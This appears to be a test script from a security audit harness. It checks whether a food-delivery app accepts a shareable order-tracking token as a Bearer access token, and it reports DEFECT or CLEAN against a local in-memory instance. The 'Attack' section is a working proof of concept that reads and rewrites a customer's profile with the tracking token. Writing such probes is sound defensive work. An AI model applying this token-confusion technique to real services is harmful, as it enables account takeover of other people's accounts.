// F-005: /track/<token> link token is issued with the same secret/format as an access token,
// so authenticate() accepts it as a Bearer token and acts as the customer. Proof: read + write /me.
import { appDir, loadApp, request, bearer, jsonHeaders, jsonBody, DEFECT, CLEAN, BROKEN, watchdog } from './helper-r1.mjs';

async function main() {
  const createApp = await loadApp(appDir());
  const app = createApp({
    dbPath: ':memory:', tokenSecret: 's1', webhookSecret: 's2',
    passwordCost: { N: 1024, r: 8, p: 1 },
    clock: Date.now, log: () => {}, demoMenu: true,
  });
  const { port } = await app.start(0);
  watchdog(30000, () => app.stop());

  const phone = '+77021112233';
  const reg = await request(port, 'POST', '/auth/register', {
    headers: jsonHeaders, body: jsonBody({ phone, name: 'Aruzhan Saparova', password: 'correct-horse' }),
  });
  if (reg.status !== 201) { await app.stop(); return BROKEN(`register failed ${reg.status}`); }
  const token = reg.json.accessToken;

  // Create an order (Beshbarmak = 3200 tenge, over the 2000 minimum).
  const order = await request(port, 'POST', '/orders', {
    headers: { ...jsonHeaders, ...bearer(token) },
    body: jsonBody({ items: [{ dishId: 1, quantity: 1 }], address: 'Abay Ave 10, apt 5', district: 'almaly' }),
  });
  if (order.status !== 201) { await app.stop(); return BROKEN(`order create failed ${order.status}: ${order.text}`); }
  const orderId = order.json.id;

  // Create the shareable tracking link.
  const share = await request(port, 'POST', `/orders/${orderId}/share`, { headers: bearer(token) });
  if (share.status !== 201 || !share.json?.path) { await app.stop(); return BROKEN(`share failed ${share.status}: ${share.text}`); }
  const trackToken = share.json.path.replace('/track/', '');

  // Control A: the real access token reads /me.
  const meReal = await request(port, 'GET', '/me', { headers: bearer(token) });
  if (meReal.status !== 200 || meReal.json?.phone !== phone) {
    await app.stop(); return BROKEN(`control failed: real token GET /me returned ${meReal.status}`);
  }
  // Control B: the tracking link itself works as intended (four fields).
  const track = await request(port, 'GET', `/track/${trackToken}`);
  const trackOk = track.status === 200 && track.json
    && 'orderId' in track.json && 'status' in track.json && 'courier' in track.json && 'updatedAt' in track.json;
  if (!trackOk) { await app.stop(); return BROKEN(`control failed: /track returned ${track.status}: ${track.text}`); }

  // Attack: use the tracking token as a Bearer access token.
  const meAsTrack = await request(port, 'GET', '/me', { headers: bearer(trackToken) });
  const patchAsTrack = await request(port, 'PATCH', '/me', {
    headers: { ...jsonHeaders, ...bearer(trackToken) }, body: jsonBody({ name: 'Taken Over' }),
  });

  await app.stop();

  const readTakeover = meAsTrack.status === 200 && meAsTrack.json?.phone === phone;
  const writeTakeover = patchAsTrack.status === 200 && patchAsTrack.json?.name === 'Taken Over';

  if (readTakeover && writeTakeover) {
    return DEFECT(`tracking token used as Bearer: GET /me=200 exposed phone ${phone}; PATCH /me=200 changed the name (account takeover)`);
  }
  if ((meAsTrack.status === 401 || meAsTrack.status === 403)
      && (patchAsTrack.status === 401 || patchAsTrack.status === 403) && trackOk) {
    return CLEAN(`tracking token rejected as Bearer (GET /me ${meAsTrack.status}, PATCH /me ${patchAsTrack.status}); /track still returns its four fields`);
  }
  return BROKEN(`inconclusive: meAsTrack=${meAsTrack.status} patchAsTrack=${patchAsTrack.status}`);
}

main().catch((e) => BROKEN('exception: ' + (e?.stack || e?.message || String(e))));
